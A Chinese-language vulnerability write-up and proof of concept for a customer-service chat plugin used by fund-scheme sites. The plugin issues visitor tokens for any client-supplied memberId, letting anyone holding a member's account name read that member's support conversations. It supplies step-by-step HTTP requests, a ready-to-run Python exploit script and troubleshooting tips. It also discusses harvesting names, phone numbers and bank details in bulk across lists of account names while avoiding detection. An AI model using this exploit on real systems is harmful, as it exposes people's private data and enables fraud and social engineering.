# SmartChat 客服插件访客身份仅由客户端 memberId 断言

## 一、结论

SaaS 客服插件（SmartChat）的访客侧接口：

```
POST /api/plugins/visitor/captcha/challenge
POST /api/plugins/visitor/register
GET  /api/plugins/visitor/messages
```

`register` 接受客户端提交的任意 `memberId`，把它当成访客身份的唯一依据：
同一 `memberId` 在不同设备/客户端注册，返回**同一个** `visitorId` 与 `sessionId`，
并签发可读该会话历史的 `token`。整个过程无鉴权、无服务端票据、验证码可整体关闭
（`captcha/challenge` 返回 `enabled:false`）。

上游资金盘把会员账号名直接拼进客服链接模板：

```
customerUrl = https://cs.<vendor-domain>/PLUGIN_<ts>_<10hex>?metadata={"memberId":"$CustomerAccount"}
```

`$CustomerAccount` 由前端明文替换。于是：**知道某会员的账号名 = 可冒用其客服访客身份并读取客服会话**。

注意边界：`sessionId` 维度是按 token 正确隔离的（拿 A 的 token 读 B 的 session 返回空），
所以这不是 sessionId IDOR，而是"token 由 memberId 免费签发"的身份断言缺陷。

## 二、前置条件

1. 目标站是白标资金盘/资金盘前台，客服链接由平台下发（`/hall/api/gohal/staffAllV3`、`staffConfig` 等
   返回的 `customerUrl` / `liveChatCustomer` 里带 `metadata={"memberId":"$CustomerAccount"}`）。
2. 已知目标会员的账号名（平台 username/uid，即模板里 `$CustomerAccount` 的取值）。
3. 无需账号、无需 token、无需 Cookie、验证码关闭。
4. 本机挂系统代理时必须 `curl --noproxy '*'` 或 `requests(trust_env=False)`，否则代理页会造成假 200。

## 三、复现步骤

### 0) 匿名取插件码与模板

```http
POST /hall/api/gohal/staffAllV3 HTTP/1.1
Host: <TENANT_HOST>
siteCode: <SITE_CODE>
currency: <CURRENCY>
Content-Type: application/json

{}
```

```json
{"code":1,"data":{"customer":{"onlineCustomers":[{
  "customerUrl":"https://cs.<vendor-domain>/PLUGIN_<ts>_<10hex>?metadata={\"memberId\":\"$CustomerAccount\"}"
}]}}}
```

充值客服 / 提现客服 / liveChatCustomer 三处通常是同一模板。
若返回里出现 `encryptType=aes`，说明占位符由服务端加签，本条不适用（客户端明文替换不成立）。

### 1) 确认访客人机验证被关闭

```http
POST /api/plugins/visitor/captcha/challenge HTTP/1.1
Host: cs.<vendor-domain>
Content-Type: application/json

{"pluginCode":"PLUGIN_<ts>_<10hex>","fingerprintHash":"<ANY_64_HEX>"}
```

```json
{"code":200,"data":{"enabled":false,"challengeId":""}}
```

### 2) 免鉴权、免验证码，用任意 memberId 换身份

```http
POST /api/plugins/visitor/register HTTP/1.1
Host: cs.<vendor-domain>
Content-Type: application/json

{
  "pluginCode": "PLUGIN_<ts>_<10hex>",
  "memberId": "<TARGET_MEMBER_ACCOUNT>",
  "requestRecoveryCredential": true,
  "email": null,
  "phone": null,
  "company": null,
  "sourceUrl": "https://cs.<vendor-domain>/PLUGIN_<ts>_<10hex>?metadata=%7B%22memberId%22%3A%22<TARGET_MEMBER_ACCOUNT>%22%7D",
  "referrerUrl": "",
  "browserInfo": "Linux + Chrome",
  "deviceType": "pc"
}
```

```json
{"code":200,"data":{"memberId":"<TARGET_MEMBER_ACCOUNT>","token":"eyJ...","visitorId":<VID>,"sessionId":<SID>}}
```

判据 A：`token` 的 payload 里 `nameid` = `visitorId`、`unique_name` = `visitor_<visitorId>`。

### 3) 换客户端再注册一次 —— 验证持久绑定

用另一个 UA / 另一个出口 / 全新 cookie jar 再打一次第 2 步，`memberId` 相同。
若返回的 `visitorId` / `sessionId` **与上次完全一致**，说明 memberId→访客身份是持久且无秘密的绑定。

### 4) 凭 token 读该会话历史消息

```http
GET /api/plugins/visitor/messages?sessionId=<SID>&direction=backward&pageSize=30&pluginCode=PLUGIN_<ts>_<10hex> HTTP/1.1
Host: cs.<vendor-domain>
Authorization: Bearer eyJ...
```

```json
{"code":200,"data":{"sessionId":<SID>,"messages":[{"messageScene":"welcome", ...}, ...]}}
```

### 5) 阴性对照（必做，避免把 IDOR 误判成本条）

```http
GET /api/plugins/visitor/messages?sessionId=<另一个访客的 SID>&direction=backward&pageSize=30&pluginCode=PLUGIN_<ts>_<10hex> HTTP/1.1
Host: cs.<vendor-domain>
Authorization: Bearer <访客A的 token>
```

```json
{"code":200,"data":{"sessionId":null,"messages":[],"total":0}}
```

不带 token 时为 `{"code":401,"message":"需要提供访问令牌"}`。
**两个对照都成立**才说明：隔离在 token 维度是对的，缺陷在"token 可由 memberId 免费换取"。

## 四、一键脚本

```python
#!/usr/bin/env python3
# python3 poc.py --cs https://cs.<vendor-domain> --plugin PLUGIN_<ts>_<10hex> --member <ACCOUNT>
import argparse, json, requests

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cs", required=True)
    ap.add_argument("--plugin", required=True)
    ap.add_argument("--member", required=True, help="目标会员账号名（= customerUrl 里 $CustomerAccount 的取值）")
    ap.add_argument("--probe-session", default=None, help="阴性对照：另一个访客的 sessionId")
    ap.add_argument("--insecure", action="store_true")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False          # 关键：别让系统代理造出假 200
    s.verify = not a.insecure
    base = a.cs.rstrip("/")
    hdr = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}

    # 1) 人机验证状态
    r = s.post(f"{base}/api/plugins/visitor/captcha/challenge", headers=hdr,
               data=json.dumps({"pluginCode": a.plugin,
                                "fingerprintHash": "0" * 64}), timeout=15)
    print("[captcha]", r.status_code, r.text[:200])

    body = {
        "pluginCode": a.plugin,
        "memberId": a.member,
        "requestRecoveryCredential": True,
        "email": None, "phone": None, "company": None,
        "sourceUrl": f"{base}/{a.plugin}?metadata=%7B%22memberId%22%3A%22{a.member}%22%7D",
        "referrerUrl": "", "browserInfo": "Linux + Chrome", "deviceType": "pc",
    }

    # 2) 换票（无 Authorization）
    r = s.post(f"{base}/api/plugins/visitor/register", headers=hdr,
               data=json.dumps(body), timeout=15)
    print("[register]", r.status_code, r.text[:300])
    d = r.json().get("data") or {}
    tok, sid = d.get("token"), d.get("sessionId")
    if not tok or not sid:
        print("[-] 未拿到 token/sessionId，终止（见 usage 里的失败原因清单）")
        return
    print(f"[+] visitorId={d.get('visitorId')} sessionId={sid}")

    # 3) 换客户端再注册，验证持久绑定
    s2 = requests.Session(); s2.trust_env = False; s2.verify = not a.insecure
    r2 = s2.post(f"{base}/api/plugins/visitor/register", headers={**hdr, "User-Agent": "Mozilla/5.0 (X11)"},
                 data=json.dumps(body), timeout=15)
    d2 = r2.json().get("data") or {}
    same = (d2.get("visitorId") == d.get("visitorId") and d2.get("sessionId") == sid)
    print("[rebind] same identity =", same, d2.get("visitorId"), d2.get("sessionId"))

    # 4) 读会话历史
    q = {"sessionId": sid, "direction": "backward", "pageSize": 30, "pluginCode": a.plugin}
    r3 = s.get(f"{base}/api/plugins/visitor/messages", params=q,
               headers={"Authorization": f"Bearer {tok}", "User-Agent": "Mozilla/5.0"}, timeout=15)
    print("[messages]", r3.status_code, r3.text[:500])

    # 5) 阴性对照：A 的 token 读 B 的 session
    if a.probe_session:
        r4 = s.get(f"{base}/api/plugins/visitor/messages",
                   params={**q, "sessionId": a.probe_session},
                   headers={"Authorization": f"Bearer {tok}", "User-Agent": "Mozilla/5.0"}, timeout=15)
        print("[negative]", r4.status_code, r4.text[:300])

    if same:
        print("[VULN] memberId 断言成立：同一 memberId 跨客户端返回同一访客身份，token 可读其会话历史")

if __name__ == "__main__":
    main()
```

## 五、失败时的常见原因

| 现象 | 原因 |
|---|---|
| register 4xx / 400 | `pluginCode` 过期或不匹配。`PLUGIN_<ts>_<10hex>` 每次部署都变，必须从 `customerUrl` 现取，不能硬编码 |
| register 返回 200 但每次 `visitorId` 不同 | 该实例已改为服务端下发访客 ID（或 memberId 未被采纳），本条不成立 |
| 拿不到 memberId 对应会话 | `memberId` 应为 `$CustomerAccount` 的真实值（账号名），不是昵称/手机号；注意大小写 |
| captcha `enabled:true` | 人机验证开着，需先过（Playwright/滑块），但更可能该实例已有防护 |
| 拿到代理页 / 假 200 | 忘了 `trust_env=False` / `--noproxy '*'` |
| `messages` 空但 sessionId 有值 | 该会员从未发起客服会话，换一个有历史会话的账号验证 |
| 想直接换 sessionId 读别人 | 不通（已实测：token 与 session 作用域绑定），别在这条路上耗时间 |

## 六、影响面与操作纪律

- 可读到的内容：会员与客服的完整历史对话，通常含真实姓名、手机号、银行卡/收款地址、充值凭证截图链接
  —— 对资金盘场景属于高价值个人信息与社工素材。
- 只读为主。写侧（发消息）未在本条验证，**不要顺手向受害者会话发消息**：会污染证据、可能触发风控。
- 若上游还有后台权限，本条可作为"按会员账号名定向捞客服记录"的批量手段（对已知账号名列表循环 register）。

## 七、同族与区分

- 与「sessionId IDOR」区分：本条 session 维度隔离正确，缺陷在身份断言。
- 与其他客服 SaaS 的同类机制（Anskefu 客户端可自算签名、OCS 访客 vid 越权、dotclouds 零鉴权会话接口）
  本质相同：**访客侧信任了客户端提供的身份/签名**。换产品时先找"身份由哪个字段断言"。